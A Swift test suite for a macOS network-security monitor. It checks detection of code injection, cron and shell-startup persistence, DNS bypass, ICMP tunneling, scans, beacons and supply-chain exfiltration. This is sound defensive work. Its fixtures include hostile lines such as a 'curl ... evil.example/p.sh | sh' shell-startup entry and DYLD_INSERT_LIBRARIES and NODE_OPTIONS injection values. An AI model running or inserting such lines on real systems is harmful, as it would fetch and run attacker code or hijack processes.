import CryptoKit
import Foundation
import Testing
@testable import MotherCapture
@testable import MotherCore

@Suite struct DetectionTests {
    // MARK: - #1 & #3: System extensions, trusted certificates, firewall, /etc/hosts

    @Test func readsSystemExtensionsFirewallAndHosts() throws {
        let dir = FileManager.default.temporaryDirectory.appending(path: UUID().uuidString)
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: dir) }

        let plistURL = dir.appending(path: "db.plist")
        let db: [String: Any] = [
            "extensions": [
                ["identifier": "com.example.filter", "teamID": "TEAM123", "state": "activated_enabled",
                 "categories": ["com.apple.system_extension.network_extension"],
                 "container": ["bundlePath": "/Applications/Filter.app"]],
                ["identifier": "com.example.old", "teamID": "TEAM123", "state": "terminated_waiting_to_uninstall_on_reboot",
                 "categories": ["com.apple.system_extension.network_extension"]],
                ["identifier": "com.apple.system.thing", "teamID": "apple", "state": "activated_enabled"],
            ]
        ]
        try PropertyListSerialization.data(fromPropertyList: db, format: .binary, options: 0).write(to: plistURL)
        let exts = ProtectionReader.readSystemExtensions(at: plistURL.path)
        #expect(exts.count == 1 && exts[0].name == "com.example.filter" && exts[0].category == "network extension")

        #expect(ProtectionReader.parseFirewallState("Firewall is disabled. (State = 0)\n") == false)
        #expect(ProtectionReader.parseFirewallState("Firewall is enabled. (State = 1)\n") == true)
        #expect(ProtectionReader.parseFirewallState("unknown") == nil)

        let hosts = ProtectionReader.parseHosts("""
            # comment
            127.0.0.1 localhost
            ::1 localhost
            255.255.255.255 broadcasthost
            192.168.1.50 dev.local
            93.184.216.34 bank.example
            0.0.0.0 tracker.example
            """)
        #expect(hosts.count == 3)
        #expect(hosts.first { $0.host == "bank.example" }?.isPublic == true)
        #expect(hosts.first { $0.host == "dev.local" }?.isPublic == false)
        #expect(hosts.first { $0.host == "tracker.example" }?.isSinkhole == true)

        var p = Protection()
        p.systemExtensions = exts
        p.trustedCertificates = ["Custom Root CA"]
        p.isFirewallOn = false
        p.hostOverrides = hosts
        let titles = p.signs.map(\.title)
        #expect(titles.contains("A system extension from someone else is active"))
        #expect(titles.contains("A custom certificate is trusted on this Mac"))
        #expect(titles.contains("macOS firewall is off"))
        #expect(titles.contains("A domain is pointed to a public address in /etc/hosts"))
        #expect(p.finding.severity == .warning, "Public /etc/hosts redirect is medium severity")
    }

    // MARK: - #2: Code injection & loose entitlements

    @Test func detectsInjectedEnvironmentVariablesAndEntitlements() {
        // Synthetic KERN_PROCARGS2 buffer: argc=2, exec path, argv[0], argv[1], envp...
        var buf: [UInt8] = [2, 0, 0, 0]
        buf += Array("/Applications/App.app/Contents/MacOS/App\0\0".utf8)
        buf += Array("App\0--flag\0HOME=/Users/test\0DYLD_INSERT_LIBRARIES=/tmp/evil.dylib\0NODE_OPTIONS=--require /tmp/x.js\0EMPTY_VAR=\0".utf8)
        let injected = ProgramInspector.injectedVariables(in: buf)
        #expect(injected == ["DYLD_INSERT_LIBRARIES", "NODE_OPTIONS"])

        // Electron app spawning its own bundled Helper with only ELECTRON_RUN_AS_NODE is normal,
        // while an external parent or extra variables must still be flagged.
        let helper = "/Applications/Example.app/Contents/Frameworks/Example Helper.app/Contents/MacOS/Example Helper"
        let mainApp = "/Applications/Example.app/Contents/MacOS/Example"
        #expect(ProgramInspector.isSelfElectronHelper(path: helper, parentPath: mainApp, variables: ["ELECTRON_RUN_AS_NODE"]))
        #expect(!ProgramInspector.isSelfElectronHelper(path: helper, parentPath: "/bin/zsh", variables: ["ELECTRON_RUN_AS_NODE"]))
        #expect(!ProgramInspector.isSelfElectronHelper(path: helper, parentPath: mainApp, variables: ["ELECTRON_RUN_AS_NODE", "NODE_OPTIONS"]))
        #expect(!ProgramInspector.isSelfElectronHelper(path: mainApp, parentPath: mainApp, variables: ["ELECTRON_RUN_AS_NODE"]))

        var tracker = ConnectionTracker(step: 1)
        tracker.date = 1_000_000
        tracker.handle(.opened(Flow(id: 1, app: "TrustedApp", pid: 42, host: "api.example.com", ip: "9.9.9.9", path: "/Applications/TrustedApp")))
        let signs = SecurityCheck(tracker: tracker, listeners: [], startup: []) { path, pid in
            var f = ProgramFacts(path: path, signature: .developer("Maker", notarized: true))
            f.isRunning = pid == 42
            f.injectedBy = pid == 42 ? ["DYLD_INSERT_LIBRARIES"] : []
            return f
        }.run()
        #expect(signs.contains { $0.level == .high && $0.title == "Program was started with settings that can load other code" })

        let looseSigns = SecurityCheck(tracker: tracker, listeners: [], startup: []) { path, _ in
            var f = ProgramFacts(path: path, signature: .developer("Maker", notarized: true))
            f.looseEntitlements = ["allow-dyld-environment-variables"]
            return f
        }.run()
        #expect(looseSigns.contains { $0.level == .low && $0.title == "Trusted app allows other code to be loaded into it" })
    }

    // MARK: - #4: Expanded persistence (ProgramArguments, cron, shell startup)

    @Test func detectsCronShellStartupAndInjectedLaunchItems() {
        #expect(ProgramInspector.summarizeArguments(program: "/bin/sh", args: ["-c", "curl x"]) == "inline command (-c)")
        #expect(ProgramInspector.summarizeArguments(program: "/usr/bin/python3", args: ["/tmp/backdoor.py"]) == "/tmp/backdoor.py")

        let cron = ProgramInspector.parseCron("""
            # comment
            PATH=/usr/bin
            */5 * * * * /tmp/agent --run
            @reboot /Users/Shared/stay
            """)
        #expect(cron.count == 2 && cron.allSatisfy { $0.kind == .cron })

        let shell = ProgramInspector.parseShellStartup("""
            export PATH="$HOME/bin:$PATH"
            alias ll='ls -la'
            curl -s https://evil.example/p.sh | sh
            export DYLD_INSERT_LIBRARIES=/tmp/lib.dylib
            /tmp/beacon &
            """, file: "/Users/test/.zshrc")
        #expect(shell.count == 3 && shell.allSatisfy { $0.kind == .shell })

        let launchInjected = StartupItem(label: "com.test.inject", file: "/Users/test/Library/LaunchAgents/a.plist", program: "/Applications/App",
                                         injectedBy: ["DYLD_INSERT_LIBRARIES"], kind: .launch)
        let tracker = ConnectionTracker(step: 1)
        let signs = SecurityCheck(tracker: tracker, listeners: [], startup: cron + shell + [launchInjected]) { path, _ in
            ProgramFacts(path: path, signature: .developer("Maker", notarized: true))
        }.run()
        #expect(signs.contains { $0.level == .high && $0.title == "Starts by itself with settings that inject code" })
        #expect(signs.contains { $0.title == "Scheduled task runs through cron" })
        #expect(signs.contains { $0.title == "Shell startup file runs a command that stands out" })
    }

    // MARK: - #5: Encrypted DNS bypass (DoH / DoT)

    @Test func detectsEncryptedDNSBypassForNonBrowsers() {
        var tracker = ConnectionTracker(step: 1)
        tracker.date = 1_000_000
        tracker.handle(.opened(Flow(id: 1, app: "Safari", pid: 10, host: "cloudflare-dns.com", ip: "1.1.1.1", port: 443, path: "/Applications/Safari")))
        tracker.handle(.opened(Flow(id: 2, app: "SneakyTool", pid: 11, host: "dns.google", ip: "8.8.8.8", port: 443, path: "/tmp/SneakyTool")))
        tracker.handle(.opened(Flow(id: 3, app: "OtherTool", pid: 12, host: nil, ip: "9.9.9.9", port: 853, path: "/usr/local/bin/other")))

        let signs = SecurityCheck(tracker: tracker, listeners: [], startup: []) { path, _ in
            ProgramFacts(path: path, signature: path.contains("Safari") ? .apple : .none)
        }.run()
        let dohSigns = signs.filter { $0.title == "Bypasses system DNS with encrypted DNS" }
        #expect(dohSigns.count == 2)
        #expect(!dohSigns.contains { $0.app == "Safari" })
        #expect(tracker.findings(window: 300).contains { $0.title == "DNS bypass" })

        // An untrusted binary pretending to be Safari must NOT get the browser DoH exemption.
        let spoofSigns = SecurityCheck(tracker: tracker, listeners: [], startup: []) { path, _ in
            ProgramFacts(path: path, signature: .none)
        }.run()
        #expect(spoofSigns.contains { $0.app == "Safari" && $0.level == .high && $0.title == "Bypasses system DNS with encrypted DNS" })
    }

    // MARK: - #6 & #7: ICMP, raw protocols, JA4 & SNI mismatch

    @Test func parsesAndFlagsIcmpRawProtoJa4AndSniMismatch() throws {
        var annotator = Annotator()
        let dns = try #require(PacketNews(line: "dns\t1.1.1.1\tok\t5.00\tA\texample.com\t9.9.9.9"))
        let sni = try #require(PacketNews(line: "name\ttcp\t10.0.0.2\t50000\t9.9.9.9\t443\tother-site.org\ttls"))
        let ja4 = try #require(PacketNews(line: "ja4\ttcp\t10.0.0.2\t50000\t9.9.9.9\t443\tt13d1516h2_8daaf6152771_e5627efa2ab1"))
        let icmp = try #require(PacketNews(line: "icmp\t9.9.9.9\t40\t12000\t300"))
        let raw = try #require(PacketNews(line: "rawproto\t9.9.9.9\t47\t5\t600"))

        var tracker = ConnectionTracker(step: 1, seesPackets: true)
        tracker.date = 1_000_000
        let flow = Flow(id: 1, app: "Mystery", pid: 5, host: nil, ip: "9.9.9.9", port: 443, localIP: "10.0.0.2", localPort: 50000, path: "/tmp/Mystery")
        for event in annotator.take([.opened(flow)], [dns, sni, ja4, icmp, raw], time: 1) {
            tracker.handle(event)
        }
        let conn = try #require(tracker.connection(1))
        #expect(conn.flow.ja4 == "t13d1516h2_8daaf6152771_e5627efa2ab1")
        #expect(conn.flow.isHostMismatch == true)

        let signs = SecurityCheck(tracker: tracker, listeners: [], startup: []) { path, _ in ProgramFacts(path: path, signature: .none) }.run()
        #expect(signs.contains { $0.title == "Unusual amount of data carried in ICMP (ping)" && $0.level == .high })
        #expect(signs.contains { $0.title == "Traffic using an unusual IP protocol (GRE)" })
        #expect(signs.contains { $0.title == "Asked for a different name than DNS gave for this address" })

        let findings = tracker.findings(window: 300).map(\.title)
        #expect(findings.contains("Unusual IP traffic") && findings.contains("Name mismatch"))

        // Privacy veil hides the IP addresses in ICMP and raw protocol events.
        var veil = Veil()
        let covered = tracker.covered(by: &veil)
        #expect(!covered.icmpActivity.contains { $0.item.ip == "9.9.9.9" })
        #expect(!covered.rawProtocols.contains { $0.item.ip == "9.9.9.9" })
    }

    // MARK: - #8: LAN port & host scanning

    @Test func detectsVerticalPortScanAndHorizontalLocalScan() {
        var tracker = ConnectionTracker(step: 1)
        tracker.date = 1_000_000
        for port in UInt16(1000)..<1020 {
            tracker.handle(.opened(Flow(id: UInt64(port), app: "Scanner", pid: 7, host: nil, ip: "192.168.1.50", port: port, path: "/tmp/Scanner")))
        }
        for host in 1...15 {
            tracker.handle(.opened(Flow(id: UInt64(2000 + host), app: "Sweeper", pid: 8, host: nil, ip: "192.168.1.\(host)", port: 22, path: "/tmp/Sweeper")))
        }
        let scans = SecurityCheck.scans(in: tracker.watched)
        #expect(scans.contains { $0.kind == .ports && $0.app == "Scanner" && $0.count == 20 })
        #expect(scans.contains { $0.kind == .hosts && $0.app == "Sweeper" && $0.count == 15 })
        #expect(tracker.findings(window: 300).contains { $0.title == "Network scanning" })
    }

    // MARK: - #9: Jitter-tolerant beacon detection

    @Test func detectsJitteredBeaconsWithoutFlaggingBursts() {
        // 10 contacts with a ~60 s base interval and ±25% random-looking jitter (between 45 s and 75 s).
        let gaps: [Double] = [48, 72, 51, 69, 55, 74, 46, 65, 58]
        var times: [Double] = [1000]
        for g in gaps { times.append(times.last! + g) }
        let jittered = SecurityCheck.beacon(of: times)
        #expect(jittered != nil && jittered?.isJittered == true && jittered?.count == 10)
        #expect(SecurityCheck.interval(of: times) != nil)

        // Wildly irregular interactive browsing should not trigger.
        let human: [Double] = [100, 105, 112, 400, 406, 1200, 1210, 3600, 3605, 9000]
        #expect(SecurityCheck.beacon(of: human) == nil)
    }

    // MARK: - #10: Local proxy / tunnel correlation

    @Test func correlatesLoopbackClientWithLocalListener() throws {
        var assembler = FlowAssembler(start: 0)
        var server = SocketReading(id: 1)
        server.app = "ssh"; server.process = "ssh"; server.pid = 100; server.path = "/usr/bin/ssh"
        server.localIP = "127.0.0.1"; server.localPort = 1080; server.state = .listen; server.time = 1

        var client = SocketReading(id: 2)
        client.app = "curl"; client.process = "curl"; client.pid = 200; client.path = "/usr/bin/curl"
        client.localIP = "127.0.0.1"; client.localPort = 54321; client.remoteIP = "127.0.0.1"; client.remotePort = 1080
        client.isLocal = true; client.state = .established; client.time = 1

        var selfPipe = SocketReading(id: 3)
        selfPipe.app = "ssh"; selfPipe.process = "ssh"; selfPipe.pid = 100; selfPipe.path = "/usr/bin/ssh"
        selfPipe.localIP = "127.0.0.1"; selfPipe.localPort = 54322; selfPipe.remoteIP = "127.0.0.1"; selfPipe.remotePort = 1080
        selfPipe.isLocal = true; selfPipe.state = .established; selfPipe.time = 1

        // Loopback sockets stay out of the main connection stream, while localLinks correlates them.
        let events = assembler.take([server, client, selfPipe], removed: [])
        #expect(events.isEmpty)
        #expect(assembler.localLinks.count == 1)
        let link = try #require(assembler.localLinks.first)
        #expect(link.clientApp == "curl" && link.serverApp == "ssh" && link.port == 1080)

        var veil = Veil()
        let hidden = veil.cover(link)
        #expect(hidden.clientApp.hasPrefix("App ") && hidden.serverApp.hasPrefix("App ") && hidden.port == 1080)

        // Closing the client removes the link.
        _ = assembler.take([], removed: [2])
        #expect(assembler.localLinks.isEmpty)
    }

    // MARK: - Follow-up improvements #1–#6

    @Test func deduplicatesVersionedPathsInSecurityCheck() {
        var tracker = ConnectionTracker(step: 1)
        tracker.date = 1_000_000
        let v1 = Flow(id: 1, app: "tool", pid: 10, host: "api.example.com", ip: "9.9.9.9", path: "/Users/x/.local/share/tool/versions/2.1.0")
        let v2 = Flow(id: 2, app: "tool", pid: 11, host: "api.example.com", ip: "9.9.9.9", path: "/Users/x/.local/share/tool/versions/2.1.1")
        tracker.handle(.opened(v1))
        tracker.date += 10
        tracker.handle(.opened(v2))
        let signs = SecurityCheck(tracker: tracker, listeners: [], startup: []) { path, _ in
            ProgramFacts(path: path, signature: .adHoc)
        }.run()
        let unvouched = signs.filter { $0.title == "Runs from the hidden folder .local" }
        #expect(unvouched.count == 1 && unvouched[0].path.hasSuffix("2.1.1"))
    }

    @Test func filtersByJa4MismatchAndDoh() throws {
        var f1 = Flow(id: 1, app: "App", pid: 1, host: "dns.google", ip: "8.8.8.8", port: 443, path: "/Applications/App")
        f1.apply(Identity(ja4: "t13d1516h2_8daaf6152771_e5627efa2ab1"))
        var idMismatch = Identity(ja4: "t13d020200_111111111111_222222222222")
        idMismatch.isHostMismatch = true
        var f2 = Flow(id: 2, app: "Other", pid: 2, host: "fake.org", ip: "9.9.9.8", port: 443, path: "/Applications/Other")
        f2.apply(idMismatch)

        var tracker = ConnectionTracker(step: 1)
        tracker.date = 1_000_000
        tracker.handle(.opened(f1)); tracker.handle(.opened(f2))
        let c1 = try #require(tracker.connection(1)), c2 = try #require(tracker.connection(2))

        let byJa4 = ConnectionFilter("ja4:8daaf6152771")
        #expect(byJa4.issue == nil && byJa4.matches(c1) && !byJa4.matches(c2))
        #expect(byJa4.words.contains("TLS fingerprint"))

        let byMismatch = ConnectionFilter("mismatch:yes")
        #expect(byMismatch.issue == nil && !byMismatch.matches(c1) && byMismatch.matches(c2))

        let byDoh = ConnectionFilter("doh:yes")
        #expect(byDoh.issue == nil && byDoh.matches(c1) && !byDoh.matches(c2))
        #expect(tracker.known(.ja4).contains("t13d1516h2_8daaf6152771_e5627efa2ab1"))
    }

    @Test func persistsJa4InArchiveAndLearnsFingerprintNovelty() throws {
        let dir = FileManager.default.temporaryDirectory.appending(path: UUID().uuidString)
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: dir) }
        let file = dir.appending(path: "history.sqlite").path
        let symmetricKey = SymmetricKey(size: .bits256)
        let key = KeyStore(find: { KeyStore.Found(key: symmetricKey, isCertain: true) }, make: { symmetricKey })

        var tracker = ConnectionTracker(step: 1)
        tracker.date = 1_700_000_000
        var flow = Flow(id: 1, app: "App", pid: 7, host: "example.com", ip: "9.9.9.9", port: 443, path: "/Applications/App")
        flow.apply(Identity(ja4: "t13d1516h2_8daaf6152771_e5627efa2ab1"))
        tracker.handle(.opened(flow))
        tracker.handle(.closed(1, .finished))
        tracker.advance(ConnectionTracker.linger + 1)

        let archive = Archive(path: file, keys: key, session: 1) { _ in .developer("Maker", notarized: true) }
        archive.save(tracker, open: true)
        #expect(archive.finish(seconds: 10))

        let reader = try #require(try ArchiveReader(file, Sealer(symmetricKey)))
        var restored: [Connection] = []
        try reader.connections(from: 0, to: .greatestFiniteMagnitude, now: 1_700_000_100) { restored.append($0); return true }
        #expect(restored.first?.flow.ja4 == "t13d1516h2_8daaf6152771_e5627efa2ab1")

        // Novelty learns fingerprints on day 1 and alerts on day 2+.
        var novelty = Novelty()
        let fp1 = Seen(.fingerprint, "/Applications/App", "t_8daaf6152771_e5627efa2ab1")
        let fp2 = Seen(.fingerprint, "/Applications/App", "t_aaaaaaaaaaaa_bbbbbbbbbbbb")
        let first = novelty.isNew(fp1, at: 0)
        let second = novelty.isNew(fp2, at: 3600)
        #expect(!first && !second)
        let fp3 = Seen(.fingerprint, "/Applications/App", "t_cccccccccccc_dddddddddddd")
        let third = novelty.isNew(fp3, at: 90_000)
        #expect(third)
    }

    @Test func explainsListenersWithLocalCallersAndThreatAlerts() throws {
        var reading = SocketReading(id: 1)
        reading.app = "mysqld"; reading.process = "mysqld"; reading.pid = 50; reading.path = "/opt/homebrew/bin/mysqld"
        reading.localIP = "127.0.0.1"; reading.localPort = 3306; reading.state = .listen
        let listener = try #require(Listener(reading))
        let caller = LocalLink(clientApp: "php", clientProcess: "php", clientPID: 99, serverApp: "mysqld", serverProcess: "mysqld", serverPID: 50, port: 3306)
        let explanation = Explanation.of(listener, facts: ProgramFacts(path: reading.path, signature: .adHoc), signs: [], localCallers: [caller])
        #expect(explanation.parts.contains { $0.title == "The port" && $0.text.contains("php (pid 99)") })

        let alert = Alert.injected("App", path: "/Applications/App", variables: ["DYLD_INSERT_LIBRARIES"], date: 100)
        #expect(alert.kind == .threat && Explanation.of(alert).level == .serious)
    }

    // MARK: - Process provenance, supply-chain destinations, persistence novelty, file sharing & network mounts

    @Test func persistsProcessOriginEncryptedAndSurfacesInInquiry() throws {
        let dir = FileManager.default.temporaryDirectory.appending(path: UUID().uuidString)
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: dir) }
        let file = dir.appending(path: "history.sqlite").path
        let symmetricKey = SymmetricKey(size: .bits256)
        let key = KeyStore(find: { KeyStore.Found(key: symmetricKey, isCertain: true) }, make: { symmetricKey })

        var tracker = ConnectionTracker(step: 1, seesPackets: true)
        tracker.date = 1_700_000_000
        let flow = Flow(id: 1, app: "node", process: "node", pid: 99_991, host: "exfil.example", ip: "9.9.9.9", port: 443,
                        path: "/usr/local/bin/node", ancestors: ["Antigravity", "zsh", "launchd"], script: "/tmp/postinstall-secret.js")
        tracker.handle(.opened(flow))
        tracker.handle(.closed(1, .finished))
        tracker.advance(ConnectionTracker.linger + 1)

        let archive = Archive(path: file, keys: key, session: 1) { _ in .adHoc }
        archive.save(tracker, open: true)
        #expect(archive.finish(seconds: 10))

        // Ancestors and script paths must be encrypted on disk.
        let disk = try Data(contentsOf: URL(filePath: file))
        #expect(disk.range(of: Data("postinstall-secret".utf8)) == nil)
        #expect(disk.range(of: Data("Antigravity".utf8)) == nil)

        let reader = try #require(try ArchiveReader(file, Sealer(symmetricKey)))
        var restored: [Connection] = []
        try reader.connections(from: 0, to: .greatestFiniteMagnitude, now: 1_700_000_100) { restored.append($0); return true }
        #expect(restored.first?.flow.ancestors == ["Antigravity", "zsh", "launchd"])
        #expect(restored.first?.flow.script == "/tmp/postinstall-secret.js")

        let origins = try reader.savedOrigins()
        #expect(origins.byPID["/usr/local/bin/node\t99991"]?.ancestors == ["Antigravity", "zsh", "launchd"])
        #expect(origins.byPID["/usr/local/bin/node\t99991"]?.script == "/tmp/postinstall-secret.js")

        // Inquiry surfaces saved origin for ended processes in list_connections and inspect_program.
        var emptyTracker = ConnectionTracker(step: 1, seesPackets: true)
        emptyTracker.date = 1_700_000_100
        let watch = Watch(tracker: emptyTracker, listeners: [], interfaces: [], engine: .reading(["en0"]), source: "test")
        let inquiry = Inquiry(startup: { [] })
        let listed = try inquiry.answer("list_connections", [:], watch, past: .open(reader))
        #expect(listed.contains("\"started_by\":[\"Antigravity\",\"zsh\",\"launchd\"]"))
        #expect(listed.contains("\"runs\":\"/tmp/postinstall-secret.js\""))

        let inspected = try inquiry.answer("inspect_program", ["name": "node"], watch, past: .open(reader))
        #expect(inspected.contains("\"started_by\":[\"Antigravity\",\"zsh\",\"launchd\"]"))
        #expect(inspected.contains("\"runs\":\"/tmp/postinstall-secret.js\""))
    }

    @Test func detectsSupplyChainNewDestinations() throws {
        #expect(SecurityCheck.isSupplyChainSensitive("/opt/homebrew/bin/node"))
        #expect(SecurityCheck.isSupplyChainSensitive("/Users/test/.rustup/toolchains/1.100.1/bin/cargo"))
        #expect(SecurityCheck.isSupplyChainSensitive("/usr/bin/curl"))
        #expect(SecurityCheck.isSupplyChainSensitive("/Users/test/.local/share/uv/python/cpython-3.12/bin/python3.12"))
        #expect(SecurityCheck.isSupplyChainSensitive("/Applications/Xcode.app/Contents/Developer/usr/libexec/git-core/git-remote-http"))
        #expect(!SecurityCheck.isSupplyChainSensitive("/Applications/Safari.app/Contents/MacOS/Safari"))
        #expect(!SecurityCheck.isSupplyChainSensitive("/Applications/Dropbox.app/Contents/MacOS/Dropbox"))

        let npmSub = Flow(id: 1, app: "pnpm", pid: 10, host: "registry.npmjs.org", ip: "104.16.1.34", port: 443, path: "/opt/homebrew/bin/pnpm")
        let npmOtherSub = Flow(id: 2, app: "pnpm", pid: 10, host: "cdn.npmjs.org", ip: "104.16.1.35", port: 443, path: "/opt/homebrew/bin/pnpm")
        let evil = Flow(id: 3, app: "pnpm", pid: 10, host: "drop.evil.example", ip: "9.9.9.9", port: 443,
                        path: "/opt/homebrew/bin/pnpm", ancestors: ["Antigravity", "zsh"], script: "postinstall.js")
        let local = Flow(id: 4, app: "pnpm", pid: 10, host: "nas.local", ip: "192.168.1.5", port: 443, path: "/opt/homebrew/bin/pnpm")
        let browser = Flow(id: 5, app: "Safari", pid: 11, host: "drop.evil.example", ip: "9.9.9.9", port: 443, path: "/Applications/Safari.app/Contents/MacOS/Safari")

        let m1 = try #require(Alert.destinationMark(for: npmSub))
        let m2 = try #require(Alert.destinationMark(for: npmOtherSub))
        let m3 = try #require(Alert.destinationMark(for: evil))
        #expect(m1.label == "npmjs.org" && m2.label == "npmjs.org" && m1.seen == m2.seen)
        #expect(Alert.destinationMark(for: local) == nil)
        #expect(Alert.destinationMark(for: browser) == nil)

        var novelty = Novelty()
        novelty.begin(m1.seen.kind, m1.seen.scope, at: 0)
        let first = novelty.isNew(m1.seen, at: 10)
        let sameDomain = novelty.isNew(m2.seen, at: 90_000)
        let newDomain = novelty.isNew(m3.seen, at: 90_000)
        #expect(!first)
        #expect(!sameDomain, "Different subdomain of same registrable domain is already known")
        #expect(newDomain, "Brand-new domain after 1-day learning triggers alert")

        let alert = Alert.newDestination(evil, destination: m3.label, date: 90_000)
        #expect(alert.kind == .threat && alert.title.contains("evil.example"))
        #expect(alert.text.contains("postinstall.js") && alert.text.contains("Antigravity < zsh"))
    }

    @Test func tracksPersistenceStartupNovelty() {
        let original = StartupItem(label: "com.example.agent", file: "/Users/test/Library/LaunchAgents/com.example.agent.plist",
                                   program: "/usr/local/bin/agent", arguments: "--watch", kind: .launch)
        let tampered = StartupItem(label: "com.example.agent", file: "/Users/test/Library/LaunchAgents/com.example.agent.plist",
                                   program: "/bin/sh", arguments: "inline command (-c)", kind: .launch)
        let cron = StartupItem(label: "cron: /tmp/x", file: "user crontab", program: "/tmp/x", arguments: "/tmp/x --run", kind: .cron)
        #expect(original.mark != tampered.mark)

        var novelty = Novelty()
        novelty.begin(.startup, "", at: 0)
        let seenOriginal = novelty.isNew(Seen(.startup, "", original.mark), at: 10)
        #expect(!seenOriginal)
        novelty.keep(only: [original.mark], .startup, "")
        // After 1-hour patience, a tampered plist or new cron triggers immediately.
        let seenTampered = novelty.isNew(Seen(.startup, "", tampered.mark), at: 4000)
        let seenCron = novelty.isNew(Seen(.startup, "", cron.mark), at: 4000)
        #expect(seenTampered && seenCron)

        let launchAlert = Alert.newStartup(tampered, date: 4000)
        let cronAlert = Alert.newStartup(cron, date: 4000)
        #expect(launchAlert.kind == .protection && launchAlert.title.contains("com.example.agent") && launchAlert.text.contains("inline command"))
        #expect(cronAlert.kind == .protection && cronAlert.title.contains("New cron job"))
    }

    @Test func detectsFileSharingProtocolsAndMountedNetworkVolumes() throws {
        #expect(AppProtocol(guessedFrom: 445, .tcp) == .smb && AppProtocol.smb.isFileSharing)
        #expect(AppProtocol(guessedFrom: 2049, .tcp) == .nfs && AppProtocol.nfs.isFileSharing)
        #expect(AppProtocol(guessedFrom: 548, .tcp) == .afp && AppProtocol.afp.isFileSharing)
        #expect(!AppProtocol.https.isFileSharing)

        var smbOut = Flow(id: 1, app: "NetAuthAgent", pid: 42, transport: .tcp, proto: .smb, host: "muse.local", ip: "172.16.12.80", port: 445,
                          path: "/System/Library/CoreServices/NetAuthAgent.app/Contents/MacOS/NetAuthSysAgent", ancestors: ["Antigravity", "launchd"])
        smbOut.opener = .here
        var smbIn = smbOut
        smbIn.opener = .there

        let share = try #require(Alert.fileShareMark(for: smbOut))
        #expect(share.target == "muse.local" && Alert.fileShareMark(for: smbIn) == nil)
        let shareAlert = Alert.fileShare(smbOut, target: share.target, date: 5000)
        #expect(shareAlert.kind == .threat && shareAlert.title.contains("muse.local") && shareAlert.title.contains("SMB"))
        #expect(shareAlert.text.contains("Antigravity < launchd") && shareAlert.filter == "dport:445")

        let volumes = ProtectionReader.parseMountedVolumes([
            (type: "apfs", source: "/dev/disk3s1s1", mountPoint: "/"),
            (type: "autofs", source: "map auto_home", mountPoint: "/System/Volumes/Data/home"),
            (type: "smbfs", source: "//user@muse.local/share", mountPoint: "/Volumes/share"),
            (type: "nfs", source: "nas.local:/export/media", mountPoint: "/Volumes/media"),
        ])
        #expect(volumes.count == 2)
        #expect(volumes[0] == .init(type: "nfs", source: "nas.local:/export/media", mountPoint: "/Volumes/media"))
        #expect(volumes[1] == .init(type: "smbfs", source: "//user@muse.local/share", mountPoint: "/Volumes/share"))

        // Live getfsstat read must succeed without touching /Volumes or prompting.
        _ = ProtectionReader.readMountedNetworkVolumes()

        var protection = Protection()
        protection.networkVolumes = volumes
        #expect(protection.signs.contains { $0.title == "A network volume is mounted (smbfs)" })
        #expect(protection.marks.count == 2)
    }

    @Test func correlatesBpfSendersWithWireAnomaliesAndUnusualL2() throws {
        var annotator = Annotator()
        annotator.interfaceByIP = ["10.0.0.2": "en0"]

        let icmp = try #require(PacketNews(line: "icmp\t9.9.9.9\t40\t12000\t300\ten0"))
        let raw = try #require(PacketNews(line: "rawproto\t9.9.9.9\t47\t5\t600\ten0"))
        let l2 = try #require(PacketNews(line: "l2\t88b5\taa:bb:cc:dd:ee:ff\t12\t1440\ten0"))
        let otherIface = try #require(PacketNews(line: "rawproto\t8.8.8.8\t4\t4\t500\tutun4"))
        let strayUdp = try #require(PacketNews(line: "peer\tudp\t10.0.0.2\t55555\t9.9.9.9\t9999"))

        var tracker = ConnectionTracker(step: 1, seesPackets: true)
        tracker.date = 1_000_000
        for event in annotator.take([], [icmp, raw, l2, otherIface, strayUdp], time: 1) {
            tracker.handle(event)
        }
        // Expire the unmatched UDP peer after 3 seconds so it becomes an unmatched outgoing packet on en0.
        tracker.date = 1_000_005
        for event in annotator.take([], [], time: 5) {
            tracker.handle(event)
        }
        #expect(tracker.unmatchedPackets.count == 1)
        #expect(tracker.unmatchedPackets[0].item == UnmatchedPacket(transport: .udp, remoteIP: "9.9.9.9", remotePort: 9999, interface: "en0"))

        // Without any BPF sender, unmatched socketless packets must NOT generate standalone signs.
        let aloneSigns = SecurityCheck(tracker: tracker, listeners: [], startup: []) { path, _ in ProgramFacts(path: path, signature: .none) }.run()
        #expect(!aloneSigns.contains { $0.evidence.joined().contains("55555") || $0.evidence.joined().contains("9999") })
        #expect(aloneSigns.contains { $0.title == "Traffic using an unusual link-layer protocol (IEEE local experimental (0x88b5))" })
        #expect(tracker.findings(window: 300).contains { $0.title == "Unusual IP traffic" && $0.evidence.contains { $0.subject.contains("0x88b5") } })

        // Active non-Mother BPF sender with increasing `sent` on en0 at t=1_000_002 correlates all en0 anomalies,
        // NOT the utun4 anomaly, and labels everything as correlated (not proven kernel PID attribution).
        var sender = PacketReader(app: "craft", process: "craft", path: "/Users/x/craft", pid: 77, date: 1_000_002)
        sender.interfaces = ["en0"]
        sender.sent = 25
        sender.noteSent(25, on: "en0", at: 1_000_002, increased: true)

        // A stale BPF sender from 10 minutes earlier must NOT correlate.
        var stale = PacketReader(app: "oldtool", process: "oldtool", path: "/Users/x/oldtool", pid: 88, date: 999_000)
        stale.interfaces = ["en0"]
        stale.sent = 10
        stale.noteSent(10, on: "en0", at: 999_000, increased: true)

        let signs = SecurityCheck(tracker: tracker, listeners: [], startup: [], readers: [sender, stale]) { path, _ in
            ProgramFacts(path: path, signature: .adHoc)
        }.run()

        let craftSign = try #require(signs.first { $0.app == "craft" && $0.title == "Goes straight to the network card" })
        let craftEvidence = craftSign.evidence.joined(separator: "\n")
        #expect(craftEvidence.contains("Correlated (same interface en0 and time window, not kernel-attributed PID)"))
        #expect(craftEvidence.contains("unusual IP protocol GRE to 9.9.9.9"))
        #expect(craftEvidence.contains("unusual ICMP traffic with 9.9.9.9"))
        #expect(craftEvidence.contains("unusual L2 IEEE local experimental (0x88b5)"))
        #expect(craftEvidence.contains("outgoing UDP to 9.9.9.9:9999 with no matching socket"))
        #expect(!craftEvidence.contains("8.8.8.8"), "Must not correlate traffic on another interface (utun4)")

        let staleSign = try #require(signs.first { $0.app == "oldtool" })
        #expect(!staleSign.evidence.joined().contains("Correlated ("), "Must not correlate outside the time window")

        let l2Sign = try #require(signs.first { $0.title.contains("0x88b5") })
